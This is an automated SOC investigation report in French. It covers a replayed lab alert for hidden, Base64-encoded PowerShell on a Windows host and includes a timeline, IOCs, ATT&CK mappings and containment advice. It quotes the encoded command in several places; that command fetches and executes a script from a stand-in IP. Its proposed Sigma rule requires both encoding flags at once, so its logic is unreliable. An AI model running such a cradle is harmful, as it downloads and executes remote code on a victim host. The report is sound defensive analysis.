# Rapport d'investigation INV-20261211-140853-d5ad0f

**Alerte** : [Alerte 100200 niv. 12] PowerShell lancé avec une commande encodée (-EncodedCommand) — Création de processus powershell.exe par LAB\jdoe (parent explorer.exe) : powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA0ADUALwBhAC4AcABzADEAJwApAA==  
**Verdict** : Vrai positif (confiance 0.95)  
**Gravité** : Élevée  
**Risque** : 73/100 (high) — gravité high, 2 IOC malveillant(s) confirmé(s)  
**Analyste** : jdupont · **Niveau d'autonomie** : N2  
**Début** : 2026-12-11T14:08:59.364+00:00 · **Fin** : 2026-12-11T14:09:02.919+00:00  
**Raison de l'arrêt** : conclusion : plan exécuté, plus aucune vérification prévue

## Résumé

L'alerte « PowerShell lancé avec une commande encodée (-EncodedCommand) » sur WIN10-01 est qualifiée de vrai positif (confiance 0.95). 5 comportement(s) suspect(s) et 0 activité(s) d'administration légitime(s) ont été identifiés. Techniques ATT&CK : T1027.010 Command Obfuscation, T1059.001 PowerShell, T1071.001 Web Protocols, T1071 Application Layer Protocol, T1105 Ingress Tool Transfer. IOC malveillants confirmés : 203.0.113.45, 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0.

## Chronologie

| Horodatage (UTC) | Hôte | Événement | Nature | Confiance | Preuves | ATT&CK |
|---|---|---|---|---|---|---|
| 2026-10-12T09:14:03.200+00:00 | WIN10-01 | Création de processus powershell.exe par LAB\jdoe (parent explorer.exe) : powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA0ADUALwBhAC4AcABzADEAJwApAA== | Observé | 0.90 | EV-019, EV-026 | T1027.010, T1059.001 |
| 2026-10-12T09:14:04.900+00:00 | WIN10-01 | Connexion réseau de powershell.exe vers 203.0.113.45:80 — IOC malveillant : 203.0.113.45 | Observé | 0.90 | EV-020, EV-049 | T1071, T1071.001 |
| 2026-10-12T09:14:04.900+00:00 | WIN10-01 | Communication probable avec une infrastructure malveillante (203.0.113.45) : canal de commande et contrôle ou de téléchargement | Déduit | 0.70 | EV-020, EV-028, EV-029 | — |
| 2026-10-12T09:14:09.400+00:00 | WIN10-01 | Création de fichier C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe par powershell.exe | Observé | 0.90 | EV-021 | T1105 |
| 2026-10-12T09:14:12.100+00:00 | WIN10-01 | Création de processus svchost-update.exe par LAB\jdoe (parent powershell.exe) : "C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe" /silent — IOC malveillant : 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 | Observé | 0.90 | EV-022, EV-027, EV-051 | — |
| 2026-10-12T09:14:20.600+00:00 | WIN10-01 | Connexion réseau de svchost-update.exe vers 203.0.113.45:443 — IOC malveillant : 203.0.113.45 | Observé | 0.90 | EV-023, EV-050 | — |
| 2026-10-12T09:14:20.600+00:00 | WIN10-01 | Communication probable avec une infrastructure malveillante (203.0.113.45) : canal de commande et contrôle ou de téléchargement | Déduit | 0.70 | EV-023, EV-028, EV-029 | — |
| 2026-10-12T09:14:20.600+00:00 | WIN10-01 | Aucune persistance observée dans la fenêtre analysée : mécanismes hors fenêtre ou non journalisés à vérifier | Hypothèse | 0.30 | — | — |

## Techniques MITRE ATT&CK

| Technique | Tactiques | Confiance | Justification | Preuves | Fragments |
|---|---|---|---|---|---|
| T1027.010 Command Obfuscation | stealth | 0.65 | Comportement observé (PowerShell execution with encoded command) correspondant au fragment T1027.010#3 de la base ATT&CK. | EV-019, EV-034 | T1027.010#3 |
| T1059.001 PowerShell | execution | 0.65 | Comportement observé (PowerShell execution with encoded command) correspondant au fragment T1059.001#2 de la base ATT&CK. | EV-019, EV-035 | T1059.001#2 |
| T1071.001 Web Protocols | command-and-control | 0.65 | Comportement observé (application layer protocol web command and control from powershell.exe) correspondant au fragment T1071.001#0 de la base ATT&CK. | EV-020, EV-039 | T1071.001#0 |
| T1071 Application Layer Protocol | command-and-control | 0.65 | Comportement observé (application layer protocol web command and control from powershell.exe) correspondant au fragment T1071#0 de la base ATT&CK. | EV-020, EV-040 | T1071#0 |
| T1105 Ingress Tool Transfer | command-and-control | 0.65 | Comportement observé (ingress tool transfer payload written to disk) correspondant au fragment T1105#0 de la base ATT&CK. | EV-021, EV-044 | T1105#0 |

## Indicateurs de compromission

| Type | Valeur | Verdict | Sources | Preuves |
|---|---|---|---|---|
| ip | `203.0.113.45` | malicious | misp, virustotal, abuseipdb | EV-028, EV-029, EV-030 |
| url | `http://203.0.113.45/a.ps1` | unknown | virustotal | EV-031 |
| sha256 | `7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0` | malicious | misp, virustotal | EV-032, EV-033 |

## Périmètre impacté

- Hôtes : WIN10-01
- Comptes : LAB\jdoe

## Corrélation d'alertes

**COR-2a5c8405aa** — séquence `None`, score 0/100, vérifiée sur les événements bruts : non (EV-012)


Aucune séquence d'attaque reconnue parmi les alertes corrélées.

> La séquence d'alertes ne prouve pas à elle seule une compromission : chaque étape doit être confirmée sur les événements bruts et l'activité doit être attribuée (titulaire légitime du compte ou attaquant).

## Hypothèses

- **H1** (supported, confiance 0.50) : Activité malveillante réelle sur WIN10-01 : PowerShell lancé avec une commande encodée (-EncodedCommand)
- **H2** (refuted, confiance 0.50) : Activité légitime (administration, outil de gestion) déclenchant la règle

## Recommandations

- Isoler l'hôte WIN10-01 du réseau (action manuelle de l'analyste : hors du périmètre de l'agent).
- Bloquer sur le proxy et le pare-feu : 203.0.113.45, 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 ; rechercher ces IOC sur l'ensemble du parc.
- Activer la journalisation des blocs de script PowerShell (événement 4104) et restreindre PowerShell (Constrained Language Mode, AppLocker).
- Confinement (validation de l'analyste) — Proposed actions, executed only after approval: isolate the host, block the C2 domain and IP at the proxy and firewall, quarantine dropped files, disable the user's sessions if the account is suspected to be compromised. (procédure malicious-powershell, EV-008)

## Étapes d'investigation recommandées

- Qualification : 1. Decode the Base64 (UTF-16LE) command line and read what it does: download, execution in memory, persistence, discovery. 2. Identify the parent process chain (Sysmon event 1 ParentImage, ParentCommandLine) and the user. 3. Extract observa (procédure malicious-powershell, EV-010)
- Investigation : - Rebuild the process tree around the alert: parent, children, and network connections (Sysmon event 3) made by the PowerShell process. A connection to the domain found in the decoded command confirms the download stage. - Look for files wr (procédure malicious-powershell, EV-011)

## Détections équivalentes (base de connaissances)

- [Sigma] Malicious Base64 Encoded PowerShell Keywords in Command Lines (EV-004) — T1059.001, T1059
- [Sigma] Suspicious PowerShell Encoded Command Patterns (EV-005) — T1059.001, T1059
- [Sigma] HackTool - Empire PowerShell Launch Parameters (EV-006) — T1059.001, T1059
- [Sigma] Suspicious Encoded PowerShell Command Line (EV-007) — T1059.001, T1059

## Références

- `wazuh:rule:100200` 100200 — PowerShell lancé avec une commande encodée (-EncodedCommand) (règle Wazuh, EV-001) — lab/wazuh/local_rules.xml
- `mitre:technique:T1059.001` T1059.001 — Command and Scripting Interpreter: PowerShell (technique ATT&CK, EV-002) — https://attack.mitre.org/techniques/T1059/001
- `mitre:technique:T1027.010` T1027.010 — Obfuscated Files or Information: Command Obfuscation (technique ATT&CK, EV-003) — https://attack.mitre.org/techniques/T1027/010
- `sigma:f26c6093-6f14-4b12-800f-0fcb46f5ffd0` Malicious Base64 Encoded PowerShell Keywords in Command Lines (détection équivalente, EV-004) — https://github.com/SigmaHQ/sigma/blob/635f1c3ae68b35600caa2868b03edf44345e2ffb/rules/windows/process_creation/proc_creation_win_powershell_base64_hidden_flag.yml
- `sigma:b9d9cc83-380b-4ba3-8d8f-60c0e7e2930c` Suspicious PowerShell Encoded Command Patterns (détection équivalente, EV-005) — https://github.com/SigmaHQ/sigma/blob/635f1c3ae68b35600caa2868b03edf44345e2ffb/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd_patterns.yml
- `sigma:79f4ede3-402e-41c8-bc3e-ebbf5f162581` HackTool - Empire PowerShell Launch Parameters (détection équivalente, EV-006) — https://github.com/SigmaHQ/sigma/blob/635f1c3ae68b35600caa2868b03edf44345e2ffb/rules/windows/process_creation/proc_creation_win_hktl_empire_powershell_launch.yml
- `sigma:ca2092a1-c273-4878-9b4b-0d60115bf5ea` Suspicious Encoded PowerShell Command Line (détection équivalente, EV-007) — https://github.com/SigmaHQ/sigma/blob/635f1c3ae68b35600caa2868b03edf44345e2ffb/rules/windows/process_creation/proc_creation_win_powershell_base64_encoded_cmd.yml
- `playbook:malicious-powershell#containment` Playbook: Encoded or obfuscated PowerShell, download cradle and command and control — Containment (requires analyst approval) (procédure, EV-008) — knowledge/playbooks/malicious-powershell.md
- `playbook:malicious-powershell#scope` Playbook: Encoded or obfuscated PowerShell, download cradle and command and control — Scope and triggers (procédure, EV-009) — knowledge/playbooks/malicious-powershell.md
- `playbook:malicious-powershell#triage` Playbook: Encoded or obfuscated PowerShell, download cradle and command and control — Triage (first 15 minutes) (procédure, EV-010) — knowledge/playbooks/malicious-powershell.md
- `playbook:malicious-powershell#investigation` Playbook: Encoded or obfuscated PowerShell, download cradle and command and control — Investigation (procédure, EV-011) — knowledge/playbooks/malicious-powershell.md

## Règles de détection proposées (non déployées)

```yaml
title: PowerShell lancé avec une commande encodée (proposée par l'agent, non déployée)
status: experimental
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\powershell.exe'
    CommandLine|contains|all:
      - ' -enc '
      - ' -encodedcommand '
  condition: selection
level: high
```

## Limites

- Rapport produit par le modèle de référence à règles (sans LLM).
- Investigation menée sur le backend de simulation (scénario rejoué).

## Plan d'investigation exécuté

| Étape | Outil | Objectif | Statut | Résultat | Audit |
|---|---|---|---|---|---|
| S1 | wazuh_rule_lookup | Lire la règle Wazuh 100200 : conditions, fréquence, règles parentes, MITRE | done | 3 élément(s) | 7 |
| S2 | knowledge_search | Retrouver les détections équivalentes (Sigma, Elastic, Splunk) et leurs faux positifs connus | done | 4 élément(s) | 9 |
| S3 | knowledge_search | Retrouver la procédure de réponse et les recommandations NIST applicables | done | 4 élément(s) | 11 |
| S4 | correlate_alerts | Corréler les alertes du même hôte, de la même IP ou du même compte | done | 2 élément(s) | 13 |
| S5 | search_logs | Reconstituer l'activité de l'hôte une heure avant et après l'alerte | done | 12 élément(s) | 15 |
| S6 | get_process_tree | Identifier le processus parent et les processus enfants | done | 2 élément(s) | 19 |
| S7 | misp_lookup | Vérifier 203.0.113.45 dans la base d'IOC MISP | done | 1 élément(s) | 23 |
| S8 | ti_lookup | Réputation de 203.0.113.45 (virustotal, abuseipdb, threatfox) | done | 2 élément(s) | 27 |
| S9 | misp_lookup | Vérifier http://203.0.113.45/a.ps1 dans la base d'IOC MISP | done | 0 élément(s) : http://203.0.113.45/a.ps1 absent de MISP | 29 |
| S10 | ti_lookup | Réputation de http://203.0.113.45/a.ps1 (virustotal, urlhaus, threatfox) | done | 1 élément(s) | 31 |
| S11 | misp_lookup | Vérifier 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 dans la base d'IOC MISP | done | 1 élément(s) | 33 |
| S12 | ti_lookup | Réputation de 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 (virustotal, malwarebazaar, threatfox) | done | 1 élément(s) | 37 |
| S13 | attack_search | Rattacher à ATT&CK : Création de processus powershell.exe par LAB\jdoe (parent explorer.exe) : powershell.exe - | done | 5 élément(s) | 39 |
| S14 | attack_search | Rattacher à ATT&CK : Connexion réseau de powershell.exe vers 203.0.113.45:80 | done | 5 élément(s) | 41 |
| S15 | attack_search | Rattacher à ATT&CK : Création de fichier C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe par powershell.exe | done | 5 élément(s) | 43 |
| S16 | search_logs | Pivot : rechercher 203.0.113.45 sur tous les hôtes | done | 2 élément(s) | 45 |
| S17 | search_logs | Pivot : rechercher 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 sur tous les hôtes | done | 1 élément(s) | 49 |

### Révisions du plan

- v1 (initial) : Plan initial : contexte de l'hôte, lignée du processus, vérification des observables.
  - ajout de S1 (wazuh_rule_lookup) — comprendre ce que la règle détecte avant d'interpréter l'alerte (récupération exacte)
  - ajout de S2 (knowledge_search) — comparer la logique de détection Wazuh à d'autres règles (recherche hybride filtrée par technique)
  - ajout de S3 (knowledge_search) — méthodologie d'investigation et actions de réponse proposées à l'analyste
  - ajout de S4 (correlate_alerts) — une alerte isolée ne raconte pas la séquence : force brute, connexion, exécution
  - ajout de S5 (search_logs) — contexte temporel indispensable à la chronologie
  - ajout de S6 (get_process_tree) — la lignée du processus distingue un usage légitime d'une exécution malveillante
  - ajout de S7 (misp_lookup) — observable externe non encore vérifié
  - ajout de S8 (ti_lookup) — observable externe non encore vérifié
  - ajout de S9 (misp_lookup) — observable externe non encore vérifié
  - ajout de S10 (ti_lookup) — observable externe non encore vérifié
- v2 (revise) : Révision : 5 étape(s) ajoutée(s) à partir des observations.
  - ajout de S11 (misp_lookup) — observable externe non encore vérifié
  - ajout de S12 (ti_lookup) — observable externe non encore vérifié
  - ajout de S13 (attack_search) — comportement suspect (powershell_encoded) non encore rattaché
  - ajout de S14 (attack_search) — comportement suspect (lolbin_external_connection) non encore rattaché
  - ajout de S15 (attack_search) — comportement suspect (payload_dropped) non encore rattaché
- v3 (revise) : Révision : 0 étape(s) ajoutée(s) à partir des observations.
- v4 (revise) : Révision : 1 étape(s) ajoutée(s) à partir des observations.
  - ajout de S16 (search_logs) — IOC malveillant confirmé (EF-11)
- v5 (revise) : Révision : 1 étape(s) ajoutée(s) à partir des observations.
  - ajout de S17 (search_logs) — IOC malveillant confirmé (EF-11)
- v6 (revise) : Révision : 0 étape(s) ajoutée(s) à partir des observations.
- v7 (revise) : Révision : 0 étape(s) ajoutée(s) à partir des observations.

## Traçabilité

- Ancrage des affirmations : 14/14 (100%)
- Journal d'audit : intègre — 54 entrées pour cette investigation, tête de chaîne `83b25c89c1cfe43c…`
- Modèle : offline / rules-baseline-1.0 · Prompts v1.2 (`b32de77c4709`) · Politique v1.0 (`9acf882ea535`) · Backend : simulation
- Base ATT&CK : enterprise-attack@2026-11-04 (tfidf-lsa-300)
- Consommation : 17 appels d'outils, 77229 jetons, 0 refus, 0 validation(s) demandée(s), 3.55 s

## Annexe : preuves citées

| Preuve | Horodatage | Source | Requête | Extrait | Empreinte | Audit |
|---|---|---|---|---|---|---|
| EV-019 | 2026-10-12T09:14:03.200+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T10:14:03.200000Z", "event_types": [], "host": "WIN10-01", "index": "wazuh-archives-*", "ioc": null, ` | Création de processus powershell.exe par LAB\jdoe (parent explorer.exe) : powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHI | `ef4719d29745` | #15 |
| EV-020 | 2026-10-12T09:14:04.900+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T10:14:03.200000Z", "event_types": [], "host": "WIN10-01", "index": "wazuh-archives-*", "ioc": null, ` | Connexion réseau de powershell.exe vers 203.0.113.45:80 | `33c32789827a` | #15 |
| EV-021 | 2026-10-12T09:14:09.400+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T10:14:03.200000Z", "event_types": [], "host": "WIN10-01", "index": "wazuh-archives-*", "ioc": null, ` | Création de fichier C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe par powershell.exe | `cc3ae57169ec` | #15 |
| EV-022 | 2026-10-12T09:14:12.100+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T10:14:03.200000Z", "event_types": [], "host": "WIN10-01", "index": "wazuh-archives-*", "ioc": null, ` | Création de processus svchost-update.exe par LAB\jdoe (parent powershell.exe) : "C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe" /silent | `8ae656d32f12` | #15 |
| EV-023 | 2026-10-12T09:14:20.600+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T10:14:03.200000Z", "event_types": [], "host": "WIN10-01", "index": "wazuh-archives-*", "ioc": null, ` | Connexion réseau de svchost-update.exe vers 203.0.113.45:443 | `f747b5b97028` | #15 |
| EV-026 | 2026-10-12T09:14:03.200+00:00 | wazuh (get_process_tree) | `{"around": "2026-10-12T09:14:03.200000Z", "host": "WIN10-01", "image": null, "pid": null, "process_guid": "{0c8a7fc2-e60` | [target] Création de processus powershell.exe par LAB\jdoe (parent explorer.exe) : powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAG | `2df4c35ff9bb` | #19 |
| EV-027 | 2026-10-12T09:14:12.100+00:00 | wazuh (get_process_tree) | `{"around": "2026-10-12T09:14:03.200000Z", "host": "WIN10-01", "image": null, "pid": null, "process_guid": "{0c8a7fc2-e60` | [child] Création de processus svchost-update.exe par LAB\jdoe (parent powershell.exe) : "C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe" /silent | `d550f982d202` | #19 |
| EV-028 | 1790000000 | misp (misp_lookup) | `{"type": "ip", "value": "203.0.113.45"}` | IOC présent dans MISP : 203.0.113.45 — événement 1201 « Campagne de hameçonnage — infrastructure de distribution » (menace élevé, to_ids=True) | `b7d773fb6989` | #23 |
| EV-029 | — | virustotal (ti_lookup) | `{"providers": ["virustotal", "abuseipdb", "threatfox"], "type": "ip", "value": "203.0.113.45"}` | VirusTotal : 203.0.113.45 — 12/94 moteurs malveillants (verdict malicious) | `cfa894bcd5df` | #27 |
| EV-030 | — | abuseipdb (ti_lookup) | `{"providers": ["virustotal", "abuseipdb", "threatfox"], "type": "ip", "value": "203.0.113.45"}` | AbuseIPDB : 203.0.113.45 — score de confiance 96/100, 211 signalement(s) (verdict malicious) | `8f8971969cb7` | #27 |
| EV-031 | — | virustotal (ti_lookup) | `{"providers": ["virustotal", "urlhaus", "threatfox"], "type": "url", "value": "http://203.0.113.45/a.ps1"}` | VirusTotal : http://203.0.113.45/a.ps1 inconnu | `1314b1e623d9` | #31 |
| EV-032 | 1790000000 | misp (misp_lookup) | `{"type": "sha256", "value": "7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0"}` | IOC présent dans MISP : 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 — événement 1201 « Campagne de hameçonnage — infrastructure de distribution » (menace élevé, to_ids=True) | `702b3c115782` | #33 |
| EV-033 | — | virustotal (ti_lookup) | `{"providers": ["virustotal", "malwarebazaar", "threatfox"], "type": "sha256", "value": "7494cbc6f4d63c8be44e69b5af7091df` | VirusTotal : 7494cbc6f4d63c8be44e69b5af7091df0722caa90b010dda6a11b489db00d8c0 — 48/94 moteurs malveillants (verdict malicious) | `527f0d18e3de` | #37 |
| EV-034 | — | mitre-attack (attack_search) | `{"k": 5, "query": "PowerShell execution with encoded command: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0` | T1027.010 Command Obfuscation (stealth) — score 1.00, fragment T1027.010#3 | `64edab995086` | #39 |
| EV-035 | — | mitre-attack (attack_search) | `{"k": 5, "query": "PowerShell execution with encoded command: powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0` | T1059.001 PowerShell (execution) — score 0.93, fragment T1059.001#2 | `40afaab50f97` | #39 |
| EV-039 | — | mitre-attack (attack_search) | `{"k": 5, "query": "application layer protocol web command and control from powershell.exe", "tactic": null}` | T1071.001 Web Protocols (command-and-control) — score 1.00, fragment T1071.001#0 | `10a497b3251f` | #41 |
| EV-040 | — | mitre-attack (attack_search) | `{"k": 5, "query": "application layer protocol web command and control from powershell.exe", "tactic": null}` | T1071 Application Layer Protocol (command-and-control) — score 0.92, fragment T1071#0 | `8c4836f805aa` | #41 |
| EV-044 | — | mitre-attack (attack_search) | `{"k": 5, "query": "ingress tool transfer payload written to disk", "tactic": null}` | T1105 Ingress Tool Transfer (command-and-control) — score 1.00, fragment T1105#0 | `88029ff00f75` | #43 |
| EV-049 | 2026-10-12T09:14:04.900+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T21:14:03.200000Z", "event_types": [], "host": null, "index": "wazuh-archives-*", "ioc": "203.0.113.4` | Connexion réseau de powershell.exe vers 203.0.113.45:80 | `33c32789827a` | #45 |
| EV-050 | 2026-10-12T09:14:20.600+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T21:14:03.200000Z", "event_types": [], "host": null, "index": "wazuh-archives-*", "ioc": "203.0.113.4` | Connexion réseau de svchost-update.exe vers 203.0.113.45:443 | `f747b5b97028` | #45 |
| EV-051 | 2026-10-12T09:14:12.100+00:00 | wazuh (search_logs) | `{"end": "2026-10-12T21:14:03.200000Z", "event_types": [], "host": null, "index": "wazuh-archives-*", "ioc": "7494cbc6f4d` | Création de processus svchost-update.exe par LAB\jdoe (parent powershell.exe) : "C:\Users\jdoe\AppData\Local\Temp\svchost-update.exe" /silent | `8ae656d32f12` | #49 |
